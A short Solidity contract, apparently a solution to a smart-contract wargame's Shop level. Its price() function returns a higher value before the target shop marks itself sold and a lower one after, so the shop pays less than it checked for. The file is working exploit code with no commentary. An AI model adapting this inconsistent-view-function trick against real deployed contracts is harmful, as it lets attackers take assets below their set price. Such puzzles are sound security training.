// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface Buyer {
    function price() external view returns (uint256);
}

interface IShop {
    function buy() external;
    function isSold() external view returns(bool);
}

contract ShopAttack is Buyer {
    uint256 public myPrice = 50;
    address public target;

    constructor(address _target) {
        target = _target;
    }

    function price() external view returns (uint256) {
        if (IShop(target).isSold()) {
            return myPrice;
        } else {
            return myPrice * 3;
        }
    }

    function buyFromShop() public {
        IShop(target).buy();
    }
}